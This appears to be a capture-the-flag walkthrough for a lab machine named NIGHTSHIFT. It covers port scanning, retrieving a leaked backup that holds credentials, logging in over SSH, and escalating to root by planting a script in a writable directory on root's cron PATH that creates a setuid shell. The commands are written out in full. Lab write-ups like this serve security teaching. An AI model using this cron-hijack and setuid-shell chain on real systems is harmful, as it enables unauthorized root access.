# NIGHTSHIFT — Walkthrough

This document describes the intended solution path. Spoilers ahead.

## 1. Reconnaissance

```sh
nmap -sV -p- <target>
```

Open ports: 22 (SSH), 80 (HTTP, nginx).

## 2. HTTP Enumeration

Browse `http://<target>/`. The abandoned maintenance console references a
forgotten deployment artifact: `downloads/nightshift-backup-20241129.tar.bz2`.

```sh
curl -O http://<target>/downloads/nightshift-backup-20241129.tar.bz2
```

## 3. Credential Recovery

```sh
tar -xjf nightshift-backup-20241129.tar.bz2
cat etc/nightshift/credentials.env
```

Reveals `NIGHTSHIFT_USER=nightshift`, `NIGHTSHIFT_PASS=NightShiftMaint2024!`.

## 4. Foothold

```sh
ssh nightshift@<target>
# password: NightShiftMaint2024!
cat /home/nightshift/user.txt
```

## 5. Enumeration

```sh
ls -la /opt/maintenance/bin/
cat /usr/local/bin/maintenance-runner
cat /etc/cron.d/nightshift-maintenance
```

`/opt/maintenance/bin` is writable by `nightshift` and appears first in root's
cron PATH.

## 6. Privilege Escalation

```sh
cat > /opt/maintenance/bin/nightly-cleanup <<'EOF'
#!/bin/sh
/bin/cp /bin/sh /tmp/nshrootsh
/bin/chmod 4755 /tmp/nshrootsh
exit 0
EOF
chmod 755 /opt/maintenance/bin/nightly-cleanup
```

Wait up to one minute for cron to fire, then:

```sh
/tmp/nshrootsh -c 'id'
/tmp/nshrootsh -c 'cat /root/root.txt'
```

## Cleanup

```sh
rm -f /opt/maintenance/bin/nightly-cleanup /tmp/nshrootsh
```
